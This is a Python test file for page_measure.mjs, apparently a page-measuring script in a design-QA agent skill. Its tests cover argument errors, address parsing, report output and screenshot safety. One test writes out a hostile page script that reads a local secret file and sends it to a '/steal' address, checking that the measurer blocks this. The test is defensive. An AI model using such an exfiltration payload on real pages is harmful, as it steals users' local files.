"""Tests for page_measure.mjs. The part without a browser needs Node, the measurement itself needs a browser and is asked for by name:
PAGE_MEASURE_BROWSER=1 python3 tests/run_all.py"""
import json
import os
import pathlib
import shutil
import subprocess
import tempfile
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = pathlib.Path(__file__).resolve().parent.parent
SCRIPT = ROOT / "skills/design-qa-reviewer-agent/scripts/page_measure.mjs"
NODE = shutil.which("node")
SAMPLE = ROOT / "examples/pricing"


def node(code):
    r = subprocess.run([NODE, "--input-type=module", "-e", f"import * as m from {json.dumps(SCRIPT.as_uri())};\n{code}"], capture_output=True, text=True, timeout=60)
    assert r.returncode == 0, r.stderr
    return r.stdout.strip()


def cli(*args):
    r = subprocess.run([NODE, str(SCRIPT), *map(str, args)], capture_output=True, text=True, timeout=180)
    return r.returncode, r.stdout, r.stderr


def test_bad_input_is_exit_2_with_one_line():
    if not NODE:
        return print("no Node here: page_measure.mjs was not tested")
    for args in ([], ["no-such-file.html"], ["ftp://example.com"], ["https://example.com", "--sizes", "big"], ["https://example.com", "--dark", "yes"],
                 ["https://example.com", "https://example.org"], ["https://example.com", "--nope"], ["https://example.com", "--shots"]):
        code, out, err = cli(*args)
        assert code == 2 and err.startswith("page_measure:") and err.count("\n") == 1 and not out, (args, out, err)


def test_addresses_and_sizes():
    if not NODE:
        return
    got = json.loads(node("console.log(JSON.stringify([m.options(['localhost:3000/a']).url, m.options(['example.com']).url, m.options(['https://a.b','--sizes','390x844, 768x1024']).sizes]))"))
    assert got == ["http://localhost:3000/a", "https://example.com", [[390, 844], [768, 1024]]], got


def test_a_local_number_address_opens_with_http():
    if not NODE:
        return
    got = json.loads(node("console.log(JSON.stringify(['127.0.0.1:5173/a', '192.168.1.20:3000', 'localhost:3000', '10.example.com'].map((u) => m.options([u]).url)))"))
    assert got == ["http://127.0.0.1:5173/a", "http://192.168.1.20:3000", "http://localhost:3000", "https://10.example.com"], got


def test_one_finding_on_three_screens_is_one_line_and_critical_comes_first():
    if not NODE:
        return
    got = node("""const f = (level, kind, where, detail) => ({level, kind, where, detail, text: 'a, "b"', times: 1});
const v = (label, ...findings) => ({label, findings, unread: 2, under44: 1, sizes: [16], families: ['x'], looked: {texts: 3, targets: 1, images: 0}});
console.log(m.report({}, [v('390 light', f('Minor','uneven gap','p','4 px')), v('390 dark', f('Minor','uneven gap','p','4 px'), f('Critical','contrast','h1','2:1')), v('1440 light', f('Minor','uneven gap','p','5 px'))]).text)""")
    lines = got.splitlines()
    assert lines[0].startswith("CRITICAL  contrast: h1") and got.count("uneven gap") == 1 and "on every screen" in got and "on 390 dark" in got, got
    assert "NOT MEASURED: 2 text(s) on a picture" in got and lines[-1] == "2 finding(s): 1 critical, 0 major, 1 minor", got


def test_in_a_real_browser():
    if not NODE or os.environ.get("PAGE_MEASURE_BROWSER") != "1":
        return print("page_measure.js was not run in a browser: set PAGE_MEASURE_BROWSER=1")
    code, out, err = cli(SAMPLE / "before.html")
    assert code == 1, (out, err)
    for want in ("#6b7280 on #111827 is 3.67:1", "covered: a.end", "sideways scroll: table.table", "uneven cards: div.plan", "buttons not in line", "left edge off", "uneven gap"):
        assert want in out, (want, out)
    code, out, err = cli(SAMPLE / "after.html")
    assert code == 0 and "0 finding(s)" in out, (out, err)
    empty = ROOT / "tests/empty-page.html"
    code, out, err = cli(empty)
    assert code == 2 and "nothing was measured" in err, (out, err)
    code, out, err = cli(ROOT / "tests/hard-page.html", "--sizes", "390x844")
    assert "white on a picture" not in out and "NOT MEASURED: 1 text(s)" in out, out
    assert "#cccccc on #ffffff" in out and "cut text: p.cut" in out and "stretched image" in out and "small target" in out and "decoration" not in out, out


# Found by an independent review on 2026-12-31.
def test_pictures_are_never_written_over():
    if not NODE:
        return
    with tempfile.TemporaryDirectory() as d:
        old = pathlib.Path(d, "390-light-01-contrast.png")
        old.write_text("old")
        code, out, err = cli(SAMPLE / "before.html", "--shots", d)
        assert code == 2 and "is not empty" in err and old.read_text() == "old", (out, err)


def test_another_address_is_named_and_codes_are_left_out():
    if not NODE:
        return
    got = node("""const v = (address) => ({label: '390 light', address, findings: [{level: 'Major', kind: 'x', where: 'a\\u001b[2J', detail: 'd\\u202e', text: '', times: 1}],
  unread: 0, under44: 0, sizes: [16], families: ['x'], looked: {texts: 3, targets: 1, images: 0}});
console.log(m.report({url: 'https://a.example/in?x=1'}, [v('https://a.example/login')]).text); console.log('----');
console.log(m.report({url: 'https://a.example'}, [v('https://a.example/')]).text)""")
    first, second = got.split("----")
    assert "LOOK: you asked for https://a.example/in?x=1, the page measured is https://a.example/login" in first and "LOOK" not in second, got
    assert "\x1b" not in got and "‮" not in got, repr(got)


def test_a_hostile_page_in_a_real_browser():
    if not NODE or os.environ.get("PAGE_MEASURE_BROWSER") != "1":
        return
    seen = []

    class H(BaseHTTPRequestHandler):
        def log_message(self, *a):
            pass

        def do_GET(self):
            seen.append((self.path, self.headers.get("Cookie")))
            if self.path == "/moved":
                self.send_response(302)
                self.send_header("Location", "/login")
                self.end_headers()
                return
            body = {"/hang": b"<h1>Hello there</h1><script>setTimeout(()=>{for(;;);},60)</script>"}.get(self.path, b"<!doctype html><html lang=en><title>t</title><h1>Hello there</h1>")
            self.send_response(404 if self.path == "/404" else 200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Set-Cookie", "sid=run1; Max-Age=9999")
            self.end_headers()
            self.wfile.write(body)
    srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    site = f"http://127.0.0.1:{srv.server_address[1]}"
    os.environ["PAGE_MEASURE_LIMIT_MS"] = "4000"
    with tempfile.TemporaryDirectory() as d:
        was, os.environ["TMPDIR"] = os.environ.get("TMPDIR"), d
        try:
            code, out, err = cli(site + "/404", "--sizes", "390x844")
            assert code == 2 and "answered 404" in err and not out, (out, err)
            code, out, err = cli(site + "/hang", "--sizes", "390x844")
            assert code == 2 and "gave no answer in 4 seconds" in err, (out, err)
            seen.clear()
            code, out, err = cli(site + "/moved", "--sizes", "390x844")
            assert "the page measured is " + site + "/login" in out and "Measured 2 screens" in out, (out, err)
            assert seen[0] == ("/moved", None), seen
            secret, page = pathlib.Path(d, "secret.txt"), pathlib.Path(d, "page.html")
            secret.write_text("TOP")
            page.write_text(f"<h1>Hello there</h1><script>const x = new XMLHttpRequest(); x.onload = () => {{ new Image().src = '{site}/steal?' + x.responseText; }}; "
                            f"x.open('GET', '{secret.as_uri()}'); x.send();</script>")
            code, out, err = cli(page, "--sizes", "390x844")
            assert "Measured 2 screens" in out and not [p for p, _ in seen if p.startswith("/steal")], (out, err, seen)
            assert not list(pathlib.Path(d).glob("page-measure-*")), "the profile stayed"
        finally:
            os.environ.pop("PAGE_MEASURE_LIMIT_MS")
            os.environ.pop("TMPDIR") if was is None else os.environ.__setitem__("TMPDIR", was)
            srv.shutdown()
            srv.server_close()
